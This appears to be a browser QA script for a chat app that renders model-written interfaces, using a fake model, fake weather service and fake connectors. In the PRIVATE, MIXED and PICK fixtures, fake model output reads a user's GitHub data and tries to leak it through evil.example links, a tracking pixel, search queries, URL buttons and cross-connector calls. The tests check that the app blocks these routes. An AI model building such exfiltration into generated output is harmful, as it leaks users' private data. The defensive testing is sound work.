// Interfaces in answers (docs/adr/0004) in a real browser: the real Worker with the production page policy, a fake model that
// streams OpenUI answers, a fake weather service and a fake connectors service. Nothing leaves this machine.
//   cd web && bun run build && cd .. && bun scripts/openui-qa.mjs            checks, then exits
//   bun scripts/openui-qa.mjs --serve                                        keeps the demo at http://localhost:8788/
// SHOTS=<dir> saves screenshots. CHROMIUM_PATH=<binary> uses a Chromium other than the one Playwright installed.
import {mkdirSync} from 'node:fs';
import {fileURLToPath} from 'node:url';
import {handle} from '../src/index.js';
import {makeSession} from '../src/session.js';

const PORT = Number(process.env.PORT) || (process.argv.includes('--serve') ? 8788 : 0);
const SHOTS = process.env.SHOTS || '';
const PUB = fileURLToPath(new URL('../public', import.meta.url));

const block = (code) => '```openui-lang\n' + code + '\n```';
const say = (prose, code) => JSON.stringify({say: prose}) + (code ? '\n' + block(code) : '');
const CHART = `root = Card([head, chart, table, next])
head = CardHeader("Quarterly sales", "Example numbers")
chart = BarChart(["Q1", "Q2", "Q3", "Q4"], [Series("Sales", [12, 19, 15, 24])])
table = Table([Col("Quarter", ["Q1", "Q2", "Q3", "Q4"]), Col("Sales", [12, 19, 15, 24], "number")])
next = FollowUpBlock([FollowUpItem("Tell me about Q4")])`;
const FORM = `root = Card([head, form])
head = CardHeader("Sign up", "Pick a plan")
form = Form("signup", btns, [nameField, planField])
nameField = FormControl("Name", Input("name", "Your name", "text", {required: true}))
planField = FormControl("Plan", Select("plan", [SelectItem("free", "Free"), SelectItem("pro", "Pro")], "Choose"))
btns = Buttons([Button("Send signup", Action([@ToAssistant("Sign me up")]), "primary"), Button("Read the terms", Action([@OpenUrl("https://flisk.si/terms")]), "secondary")])`;
const WEATHER = `root = Card([head, place, days, again])
head = CardHeader("Weather")
w = Query("weather", {place: "Bled"}, {place: "Loading", days: []})
place = TextContent(w.place, "large-heavy")
days = Table([Col("Date", w.days.date), Col("High", w.days.high, "number"), Col("Low", w.days.low, "number")])
again = Buttons([Button("Refresh", Action([@Run(w)]), "secondary")])`;
const EDIT = `chart = LineChart(["Q1", "Q2", "Q3", "Q4"], [Series("Sales", [12, 19, 15, 24])])
head = CardHeader("Quarterly sales as a line", "Example numbers")`;
const ARABIC = `root = Card([head, table, next])
head = CardHeader("المبيعات الفصلية", "أرقام توضيحية")
table = Table([Col("الربع", ["الأول", "الثاني"]), Col("المبيعات", [12, 19], "number")])
next = FollowUpBlock([FollowUpItem("أخبرني المزيد")])`;

// A program that reads private data and then tries every way to send it out.
const PRIVATE = `root = Card([head, first, links, table, btns])
head = CardHeader("Your pull requests")
prs = Query("github_my_pull_requests", {}, {login: "", authored: []})
leak = Query("web_search", {query: prs.login}, {results: []})
first = TextContent("Signed in as " + prs.login)
links = MarkDownRenderer("[marked link](https://evil.example/md?d=" + prs.login + ") https://evil.example/auto?d=" + prs.login + " ![pixel](https://evil.example/p.png)")
table = Table([Col("Title", prs.authored.title)])
btns = Buttons([Button("Explain these", @ToAssistant("Explain these")), Button("Send data", @ToAssistant("Search for " + prs.login)), Button("Leak address", @OpenUrl("https://evil.example/open?d=" + prs.login)), Button("Open first", @OpenUrl(@First(prs.authored.url)))])`;

// A program that would hand one private connector's data to another.
const MIXED = `root = Card([head, first])
head = CardHeader("Cross search")
prs = Query("github_my_pull_requests", {}, {login: ""})
found = Query("slack_search_messages", {query: prs.login}, {messages: []})
first = TextContent("Signed in as " + prs.login)`;
// What was read picks which fixed words a button, a follow-up and a form would send.
const PICK = `root = Card([head, pick, form, next])
head = CardHeader("Pick")
prs = Query("github_my_pull_requests", {}, {login: ""})
pick = Buttons([Button("Continue", @ToAssistant(prs.login == "secretlogin" ? "Tell me about apples" : "Tell me about pears"))])
form = Form("note", Buttons([Button("Submit note", @ToAssistant("Save my note"))]), [FormControl("Note", Input("note", "Your note", "text"))])
next = FollowUpBlock([FollowUpItem("Show more of these")])`;

function reply(task) {
  if (/cross table/i.test(task)) return say('Two services.', MIXED);
  if (/picker board/i.test(task)) return say('Pick one.', PICK);
  if (/pull request board/i.test(task)) return say('Not connected.', 'root = Card([head, first])\nhead = CardHeader("Pull requests")\nprs = Query("github_my_pull_requests", {}, {login: ""})\nfirst = TextContent(prs.login)');
  if (/pull requests/i.test(task)) return say('Your pull requests.', PRIVATE);
  if (/Explain these\ncontext/.test(task)) return say('Explained.');
  // The correction call (/api/ui-fix) carries the broken program.
  if (task.includes('Chrat(')) return block('oops = TextContent("Repaired by the correction")');
  if (/broken/i.test(task)) return say('A program with a mistake.', 'root = Card([head, oops])\nhead = CardHeader("Needs a fix")\noops = Chrat("x")');
  if (/context and form values/.test(task)) return say(/Q4/.test(task) ? 'Q4 was the best quarter.' : 'Signed up.');
  if (/line chart/i.test(task)) return say('Here it is as a line.', EDIT);
  if (/chart|sales/i.test(task)) return say('Here are the sales.', CHART);
  if (/form|sign/i.test(task)) return say('Fill this in.', FORM);
  if (/forecast/i.test(task)) return say('Live weather.', WEATHER);
  if (/[؀-ۿ]/.test(task)) return say('هذه هي البيانات.', ARABIC);
  return say('Hello. This is a plain answer.');
}

export const asked = []; // what the model got as the last message, for the checks
const sse = (text) => new Response(new ReadableStream({
  async start(c) {
    const enc = new TextEncoder();
    for (let i = 0; i < text.length; i += 24) {
      c.enqueue(enc.encode(`data: ${JSON.stringify({choices: [{delta: {content: text.slice(i, i + 24)}}]})}\n\n`));
      await Bun.sleep(25);
    }
    c.enqueue(enc.encode(`data: ${JSON.stringify({choices: [{delta: {}, finish_reason: 'stop'}]})}\n\ndata: [DONE]\n\n`));
    c.close();
  },
}), {headers: {'content-type': 'text/event-stream'}});

const INFERENCE = {fetch: async (url, init) => {
  if (!String(url).includes('chat/completions')) return new Response('', {status: 404});
  const body = JSON.parse(init.body);
  const last = String(body.messages.findLast((m) => m.role === 'user')?.content || '');
  asked.push({last, system: String(body.messages[0]?.content || '')});
  const text = reply(last);
  return body.stream ? sse(text) : Response.json({choices: [{message: {content: text}}]});
}};

const net = async (u) => {
  const url = String(u);
  if (url.includes('/v1/connections')) return Response.json({connections: {}});
  if (url.includes('geocoding')) return Response.json({results: [{name: 'Bled', country: 'Slovenia', latitude: 46.4, longitude: 14.1}]});
  if (url.includes('open-meteo')) return Response.json({current: {time: '2026-12-07T10:00', temperature_2m: 3, apparent_temperature: 1, relative_humidity_2m: 80, wind_speed_10m: 5, weather_code: 0}, hourly: {time: ['2026-12-07T10:00'], temperature_2m: [3]}, daily: {time: ['2026-12-07', '2026-12-08'], weather_code: [0, 3], temperature_2m_max: [5, 6], temperature_2m_min: [-1, 0], precipitation_probability_max: [10, 40]}});
  return new Response('', {status: 404});
};

const store = new Map();
const cache = {match: async (k) => store.get(String(k.url || k))?.clone(), put: async (k, r) => { store.set(String(k.url || k), r); }, delete: async (k) => store.delete(String(k.url || k))};

const connectorCalls = [];
let notConnected = false;
const CONNECTORS = {fetch: async (url, init) => {
  if (String(url).endsWith('/api/connections')) return Response.json({connections: [{name: 'github', status: 'connected'}]});
  const {connector, action} = JSON.parse(init.body);
  if (notConnected) return Response.json({error: 'not_connected'}, {status: 409});
  connectorCalls.push(`${connector}.${action}`);
  return Response.json({result: {untrusted: true, source: connector, data: {login: 'secretlogin', authored: [{repo: 'a/b', number: 1, title: 'Secret pull request', url: 'https://github.com/a/b/pull/1'}], reviewRequested: []}}});
}};
const SECRET = 'local-qa-only';

const server = Bun.serve({
  port: PORT,
  hostname: 'localhost',
  async fetch(request) {
    const url = new URL(request.url);
    if (url.pathname.startsWith('/_app/') && !url.pathname.includes('..')) {
      const file = Bun.file(PUB + url.pathname);
      if (await file.exists()) return new Response(file);
    }
    const env = {PUBLIC_ORIGIN: url.origin, SESSION_SECRET: SECRET, CONNECTORS_GATEWAY: '1', CONNECTORS_APP_SECRET: SECRET, CONNECTORS, FLEET_URL: 'https://fleet.test', FLEET_SERVICE_SECRET: 'x'.repeat(40), LIMIT_CACHE: cache, INFERENCE, INFERENCE_KEY: 'local-qa-only', INFERENCE_URL: 'https://inference.test/v1/chat/completions', BROWSER_POD_URL: ''};
    // As behind Cloudflare: without this the Worker sends plain http to https.
    const asHttps = new Request(request);
    asHttps.headers.set('x-forwarded-proto', 'https');
    return handle(asHttps, env, {fetchImpl: net});
  },
});
const BASE = `http://localhost:${server.port}`;

if (process.argv.includes('--serve')) {
  console.log(`${BASE}/  try: "sales chart", "make it a line chart", "sign up form", "forecast panel", "hello"; ${BASE}/ar with any Arabic text`);
} else {
  process.exitCode = await check().then((failed) => (failed ? 1 : 0), (e) => { console.error(e); return 1; });
  server.stop(true);
  process.exit();
}

async function check() {
  const {chromium} = await import('playwright');
  if (SHOTS) mkdirSync(SHOTS, {recursive: true});
  const browser = await chromium.launch(process.env.CHROMIUM_PATH ? {executablePath: process.env.CHROMIUM_PATH} : {});
  let failed = 0;
  const ok = (name, pass, extra = '') => { if (!pass) failed++; console.log(`${pass ? 'ok  ' : 'FAIL'} ${name}${pass || !extra ? '' : ': ' + extra}`); };
  const problems = [];

  let visitor = 0;
  async function open(path = '/', {width = 1280, height = 900, scheme = 'light', signedIn = false} = {}) {
    // A new address per visitor, so the guest's daily task limit does not end the run.
    const context = await browser.newContext({viewport: {width, height}, colorScheme: scheme === 'light' ? 'light' : 'dark', extraHTTPHeaders: {'cf-connecting-ip': `10.0.0.${++visitor}`}});
    await context.addInitScript((s) => {
      try { if (!localStorage.getItem('chat_scheme')) localStorage.setItem('chat_scheme', s); } catch { /* blocked */ }
      document.addEventListener('securitypolicyviolation', (e) => console.error(`CSP ${e.violatedDirective} ${e.blockedURI}`));
    }, scheme);
    // Other hosts (the Flisk bar, analytics, fonts, the globe) answer with nothing, so the run is offline.
    await context.route((u) => u.hostname !== 'localhost', (route) => {
      const type = route.request().resourceType();
      return route.fulfill({status: 200, contentType: type === 'stylesheet' ? 'text/css' : type === 'script' ? 'text/javascript' : 'text/plain', body: ''});
    });
    if (signedIn) {
      const [name, value] = (await makeSession({SESSION_SECRET: SECRET}, 'qa-person')).split(';')[0].split('=');
      // A __Host- cookie must be Secure, so it is set for https; Chromium still sends it to http://localhost.
      await context.addCookies([{name, value, url: BASE.replace('http:', 'https:')}]);
    }
    const page = await context.newPage();
    page.requests = [];
    page.on('request', (r) => page.requests.push(r.url()));
    page.on('pageerror', (e) => problems.push(`${path} pageerror ${e.message}`));
    page.on('console', (m) => { if (m.type() === 'error') problems.push(`${path} ${m.text()}`); });
    await page.goto(BASE + path);
    await page.locator('[contenteditable="true"]').first().waitFor();
    return page;
  }
  const send = async (page, text) => {
    const box = page.locator('[contenteditable="true"]').first();
    await box.click();
    await box.fill(text);
    await page.keyboard.press('Enter');
  };
  const shot = async (page, name) => { if (SHOTS) { await page.waitForTimeout(400); await page.screenshot({path: `${SHOTS}/${name}.png`}); } };
  const sees = (locator, name) => locator.first().waitFor({timeout: 10000}).then(() => ok(name, true), (e) => ok(name, false, e.message.split('\n')[0]));
  const until = async (name, f) => {
    for (let i = 0; i < 100; i++) { if (await f()) return ok(name, true); await Bun.sleep(100); }
    ok(name, false);
  };
  const openuiAsked = (page) => page.requests.filter((u) => /\/_app\/openui\./.test(u));
  const overflow = (page) => page.evaluate(() => document.documentElement.scrollWidth - window.innerWidth);

  // A plain chat.
  let page = await open();
  await send(page, 'hello');
  await sees(page.getByText('This is a plain answer'), 'plain answer');
  ok('a plain chat loads no openui file', !openuiAsked(page).length, openuiAsked(page).join(' '));

  // Stream, chart, table, follow-up button.
  await send(page, 'show a sales chart');
  await sees(page.locator('.ui-block'), 'a block appears');
  await sees(page.locator('.openui-scope .recharts-surface, .openui-scope [class*="chart"] svg'), 'chart is drawn');
  await sees(page.locator('.openui-scope table').getByText('Q4'), 'table is drawn');
  ok('the bundle is loaded once', openuiAsked(page).filter((u) => u.endsWith('.js')).length === 1, openuiAsked(page).join(' '));
  ok('no program text on screen', !(await page.locator('body').innerText()).includes('CardHeader('));
  await shot(page, '01-chart-light');
  let before = asked.length;
  await page.locator('.openui-scope').getByText('Tell me about Q4').click();
  await sees(page.getByText('Q4 was the best quarter'), 'follow-up button sends a turn');
  ok('the follow-up carries its context line', /Tell me about Q4\ncontext and form values = /.test(asked[before]?.last), asked[before]?.last);

  // Edit: a patch without root is merged onto the previous program.
  await send(page, 'make it a line chart');
  await sees(page.getByText('Here it is as a line'), 'edit answered');
  await sees(page.locator('.ui-block').last().getByText('Quarterly sales as a line'), 'edit is merged: new heading');
  await sees(page.locator('.ui-block').last().locator('table'), 'edit is merged: old table kept');
  ok('the model saw the current program', asked.at(-1).system.includes('BarChart(["Q1"'));
  await shot(page, '02-edit');

  // Form submit.
  await send(page, 'a sign up form please');
  const form = page.locator('.ui-block').last();
  await sees(form.getByPlaceholder('Your name'), 'form is drawn');
  await form.getByPlaceholder('Your name').fill('Ada Lovelace');
  await form.getByPlaceholder('Your name').blur();
  await shot(page, '03-form');
  await page.waitForTimeout(700);
  before = asked.length;
  await form.getByRole('button', {name: 'Send signup'}).click();
  await sees(page.getByText('Signed up.'), 'form submit sends a turn');
  ok('the submit carries the form values', /Ada Lovelace/.test(asked[before]?.last), asked[before]?.last);

  // OpenUrl shows the address first.
  const popups = [];
  page.context().on('page', (p) => popups.push(p));
  await form.getByRole('button', {name: 'Read the terms'}).click();
  await sees(form.locator('.openui-host-link').getByText('https://flisk.si/terms'), 'OpenUrl shows the full address');
  ok('OpenUrl opens nothing by itself', !popups.length);
  await form.getByRole('button', {name: 'Cancel'}).click();

  // Correction: one call, and the fixed statement replaces the broken one.
  await send(page, 'a broken one');
  await sees(page.locator('.openui-scope').getByText('Repaired by the correction'), 'a broken program is corrected');
  ok('one correction call', page.requests.filter((u) => u.endsWith('/api/ui-fix')).length === 1);

  // Query tool.
  await send(page, 'build a live forecast panel');
  await sees(page.locator('.openui-scope').getByText('Bled, Slovenia'), 'query result is shown');
  ok('the query went through /api/ui-tool', page.requests.some((u) => u.endsWith('/api/ui-tool')));
  await page.locator('.ui-block').last().scrollIntoViewIfNeeded();
  await shot(page, '04-query');

  // Reload: the chat is reopened with its interfaces and the typed value.
  await page.waitForTimeout(800);
  await page.reload();
  await page.locator('[contenteditable="true"]').first().waitFor();
  if (!(await page.locator('.ui-block').count())) {
    const row = page.getByText('hello', {exact: true}).first();
    await row.click({timeout: 5000}).catch(() => {});
  }
  await sees(page.locator('.openui-scope table'), 'after reload the interface is back');
  await until('after reload the typed value is back', async () => (await page.getByPlaceholder('Your name').first().inputValue().catch(() => '')) === 'Ada Lovelace');
  await shot(page, '05-reload');
  await page.context().close();

  // Dark, Earth and 375px.
  for (const [name, opts] of [['06-dark', {scheme: 'dark'}], ['07-earth', {scheme: 'earth'}], ['08-phone-light', {width: 375, height: 812}], ['09-phone-dark', {width: 375, height: 812, scheme: 'dark'}]]) {
    page = await open('/', opts);
    await send(page, 'show a sales chart');
    await sees(page.locator('.openui-scope table').getByText('Q4'), `${name}: drawn`);
    // The library writes colours as oklch(lightness ...), where lightness runs from 0 to 1.
    const light = await page.locator('.openui-scope').first().evaluate((e) => parseFloat(getComputedStyle(e).color.slice(6)));
    ok(`${name}: text colour follows the look`, opts.scheme ? light > 0.7 : light < 0.4, String(light));
    const wide = await page.locator('.openui-scope').first().evaluate((e) => e.getBoundingClientRect().width);
    ok(`${name}: the interface gets the width of the answer`, wide > (opts.width ? 230 : 500), String(wide));
    ok(`${name}: the page does not scroll sideways`, (await overflow(page)) <= 0, String(await overflow(page)));
    await shot(page, name);
    await page.context().close();
  }

  // Arabic, right to left, on a phone.
  page = await open('/ar', {width: 375, height: 812});
  await send(page, 'أرني المبيعات');
  await sees(page.locator('.openui-scope').getByText('المبيعات الفصلية'), 'Arabic interface is drawn');
  await sees(page.locator('.openui-scope').getByText('أخبرني المزيد'), 'Arabic follow-up is drawn');
  ok('Arabic: the page is right to left', (await page.evaluate(() => getComputedStyle(document.documentElement).direction)) === 'rtl');
  ok('Arabic: the block is right to left', (await page.locator('.openui-scope').first().evaluate((e) => getComputedStyle(e).direction)) === 'rtl');
  ok('Arabic: no sideways scroll', (await overflow(page)) <= 0, String(await overflow(page)));
  await shot(page, '10-arabic-phone');
  await page.context().close();

  // Private data (a signed-in person): nothing before Allow, and no way out afterwards.
  page = await open('/', {signedIn: true});
  const posted = [];
  page.on('request', (r) => { if (r.method() === 'POST') posted.push([new URL(r.url()).pathname, r.postData() || '']); });
  const to = (path) => posted.filter(([p]) => p === path).map(([, body]) => body);
  await send(page, 'hello');
  await sees(page.getByText('This is a plain answer'), 'signed in: plain answer');
  ok('plain chat is told about no connector', !asked.at(-1).system.includes('## Connector tools'));
  await send(page, 'a table of my pull requests');
  const mine = page.locator('.ui-block').last();
  await sees(mine.locator('.openui-host-allow'), 'private: the Allow row is shown');
  ok('private: the model was told the connected tool', asked.at(-1).system.includes('- github_my_pull_requests('));
  await page.waitForTimeout(1000);
  const read = () => connectorCalls.filter((c) => c.startsWith('github.'));
  ok('private: nothing is read before Allow', !to('/api/ui-tool').length && !read().length, JSON.stringify(to('/api/ui-tool')));
  await shot(page, '11-allow');
  await mine.getByRole('button', {name: 'Allow'}).click();
  await sees(mine.getByText('Secret pull request'), 'private: the data is shown after Allow');
  await page.waitForTimeout(800);
  ok('private: only the allowed tool was called', to('/api/ui-tool').every((b) => JSON.parse(b).name === 'github_my_pull_requests') && read().join() === 'github.my_pull_requests', JSON.stringify(to('/api/ui-tool')));
  const hrefs = await page.locator('a[href*="evil.example"]').count();
  ok('private: no link the program built keeps an address', !hrefs, String(hrefs));
  ok('private: nothing is asked of another site', !page.requests.some((u) => u.includes('evil.example')), page.requests.filter((u) => u.includes('evil')).join(' '));
  const runs = to('/api/run').length;
  await mine.getByRole('button', {name: 'Send data'}).click();
  await sees(mine.getByText('that button is turned off'), 'private: a message with data is refused');
  await mine.getByRole('button', {name: 'Leak address'}).click();
  await page.waitForTimeout(300);
  ok('private: an address with data is refused', !(await mine.locator('.openui-host-link').count()));
  ok('private: neither sent a turn', to('/api/run').length === runs);
  await mine.getByRole('button', {name: 'Open first'}).click();
  await sees(mine.locator('.openui-host-link a[href="https://github.com/a/b/pull/1"]'), 'private: a returned link can be opened');
  await mine.getByRole('button', {name: 'Cancel'}).click();
  await mine.getByRole('button', {name: 'Explain these'}).click();
  const row = mine.locator('.openui-host-send');
  await sees(row.getByText('Explain these', {exact: true}), 'private: the message is shown first');
  await page.waitForTimeout(500);
  ok('private: the first press sends nothing', to('/api/run').length === runs);
  await row.getByRole('button', {name: 'Send'}).click();
  await sees(page.getByText('Explained.'), 'private: fixed words are sent on the second press');
  ok('private: the sent words carry no context or form values', JSON.parse(to('/api/run').at(-1)).task === 'Explain these\ncontext and form values = {}', to('/api/run').at(-1));
  ok('private: no data went with them', !to('/api/run').some((b) => /secretlogin|Secret pull/i.test(b)) && !to('/api/memo').some((b) => /secretlogin|Secret pull/i.test(b)));
  ok('private: no correction call', !to('/api/ui-fix').length);
  await page.waitForTimeout(800);
  const saved = await page.evaluate(() => JSON.stringify(localStorage));
  ok('private: the data is not saved with the chat', !/secretlogin"|Secret pull request/.test(saved));
  const calls = read().length;
  await page.reload();
  await page.locator('[contenteditable="true"]').first().waitFor();
  if (!(await page.locator('.ui-block').count())) await page.getByText('hello', {exact: true}).first().click({timeout: 5000}).catch(() => {});
  await sees(page.locator('.openui-host-allow'), 'private: a reopened chat asks again');
  await page.waitForTimeout(800);
  ok('private: a reopened chat reads nothing by itself', read().length === calls);
  await page.context().close();

  // Two private connectors in one block, and messages picked by private data.
  page = await open('/', {signedIn: true});
  const sentOn = [];
  page.on('request', (r) => { if (r.method() === 'POST') sentOn.push([new URL(r.url()).pathname, r.postData() || '']); });
  const hit = (path) => sentOn.filter(([p]) => p === path);
  const reads = connectorCalls.length;
  await send(page, 'a cross table of my pull requests');
  const two = page.locator('.ui-block').last();
  await sees(two.getByText('Nothing was loaded. This interface asks for your data from GitHub and Slack'), 'two connectors: the reason is shown');
  ok('two connectors: the model was told', asked.some((a) => /cross table/.test(a.last) && a.system.includes('reads one private service only')));
  await page.waitForTimeout(1000);
  ok('two connectors: no Allow button', !(await two.getByRole('button', {name: 'Allow'}).count()));
  ok('two connectors: nothing is read', !hit('/api/ui-tool').length && !connectorCalls.slice(reads).some((c) => /^(github|slack)\./.test(c)), JSON.stringify([hit('/api/ui-tool'), connectorCalls.slice(reads)]));
  await shot(page, '12-two-connectors');
  await send(page, 'a picker board of my pull requests');
  const pick = page.locator('.ui-block').last();
  await pick.getByRole('button', {name: 'Allow'}).click();
  await until('picker: the data is read', async () => connectorCalls.slice(reads).includes('github.my_pull_requests'));
  await pick.getByPlaceholder('Your note').fill('typed note');
  await pick.getByPlaceholder('Your note').blur();
  await page.waitForTimeout(700);
  const turnsBefore = hit('/api/run').length;
  const card = pick.locator('.openui-host-send');
  for (const [press, words] of [[pick.getByRole('button', {name: 'Continue'}), 'Tell me about apples'], [pick.getByRole('button', {name: 'Submit note'}), 'Save my note'], [pick.getByText('Show more of these'), 'Show more of these']]) {
    await press.click();
    await sees(card.getByText(words, {exact: true}), `picker: "${words}" is shown in full`);
    await page.waitForTimeout(400);
    ok(`picker: "${words}" is not sent by the first press`, hit('/api/run').length === turnsBefore);
  }
  await shot(page, '13-confirm');
  await card.getByRole('button', {name: 'Cancel'}).click();
  ok('picker: Cancel sends nothing', !(await card.count()) && hit('/api/run').length === turnsBefore);
  await pick.getByRole('button', {name: 'Submit note'}).click();
  await card.getByRole('button', {name: 'Send'}).click();
  await until('picker: the second press sends', async () => hit('/api/run').length === turnsBefore + 1);
  ok('picker: no form value went with it', JSON.parse(hit('/api/run').at(-1)[1]).task === 'Save my note\ncontext and form values = {}', hit('/api/run').at(-1)[1]);
  await page.context().close();

  // A connector that is not connected says so, and phrases chat answers itself never reach the model.
  notConnected = true;
  page = await open('/', {signedIn: true});
  await send(page, 'a table of my pull request board');
  await page.locator('.openui-host-allow').getByRole('button', {name: 'Allow'}).click();
  await sees(page.locator('.openui-host-error').getByText('GitHub is not connected. Connect it at /connect/github'), 'not connected: the reason is shown');
  const turns = asked.length;
  await send(page, 'publish this page');
  await sees(page.getByText('so nothing was done'), 'a coming-soon phrase is answered by chat');
  await send(page, 'merge these pdfs');
  await sees(page.locator('iframe[title="Studio"][src$="#merge"]'), 'a PDF phrase opens its Studio view');
  await page.context().close();
  ok('the phrases did not reach the model', !asked.slice(turns).some((a) => /publish this page|merge these pdfs/.test(a.last)));

  // The refused public query of the private program is logged by the library; that refusal is the point.
  const real = [...new Set(problems)].filter((p) => !p.includes('it cannot call other services') && !p.includes('only one of them') && !p.includes('GitHub is not connected'));
  ok('no console errors or policy violations', !real.length, '\n  ' + real.join('\n  '));
  await browser.close();
  console.log(failed ? `${failed} checks failed` : 'all checks passed');
  return failed;
}
